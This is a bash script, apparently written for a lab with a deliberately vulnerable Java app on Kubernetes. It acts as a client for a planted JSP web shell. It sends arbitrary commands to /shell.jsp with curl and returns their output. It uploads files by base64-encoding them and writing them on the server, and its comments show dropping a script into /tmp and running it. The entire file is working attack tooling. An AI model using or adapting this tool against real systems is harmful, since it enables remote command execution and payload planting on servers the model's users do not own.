#!/bin/bash
export HOST=$(kubectl get svc app1-java-vuln-app-service -n app1 -o jsonpath='{.status.loadBalancer.ingress[*].hostname}')

echo

# Check for at least one argument
if [ $# -lt 1 ]; then
  echo "Usage:"
  echo "  $0 <command>"
  echo "  $0 upload <local_file_path> <remote_target_path>"
  exit 1
fi

COMMAND="$@"
OUT=0

# Remote command execution helper
remote_exec () {
    echo "[+] Executing '$2' on $HOST"
    OUT=$(curl -s --data-urlencode "cmd=$2" "http://${HOST}/shell.jsp" | tr -d '\0')
    echo
    echo
}

# File upload handler
upload_file () {
  LOCAL_FILE="$1"
  REMOTE_FILE="$2"

  if [ ! -f "$LOCAL_FILE" ]; then
    echo "[-] Local file '$LOCAL_FILE' not found"
    exit 1
  fi

  echo "[+] Uploading $LOCAL_FILE to $REMOTE_FILE on $HOST"

  BASE64_DATA=$(base64 -w 0 "$LOCAL_FILE")

  CMD="echo $BASE64_DATA | base64 -d > $REMOTE_FILE"
  remote_exec OUT "$CMD"
}

# Main logic
if [ "$1" == "upload" ]; then
  if [ $# -ne 3 ]; then
    echo "Usage: $0 upload <local_file_path> <remote_target_path>"
    exit 1
  fi
  upload_file "$2" "$3"
else
  remote_exec OUT "$COMMAND"
  echo "=========== OUTPUT ============"
  echo "$OUT"
  echo "=========== END ============"
  echo
fi



# Upload local script.sh to /tmp/script.sh on remote host
#./remote_exec.sh upload ./script.sh /tmp/script.sh

# Execute the script after uploading
#./remote_exec.sh "bash /tmp/script.sh"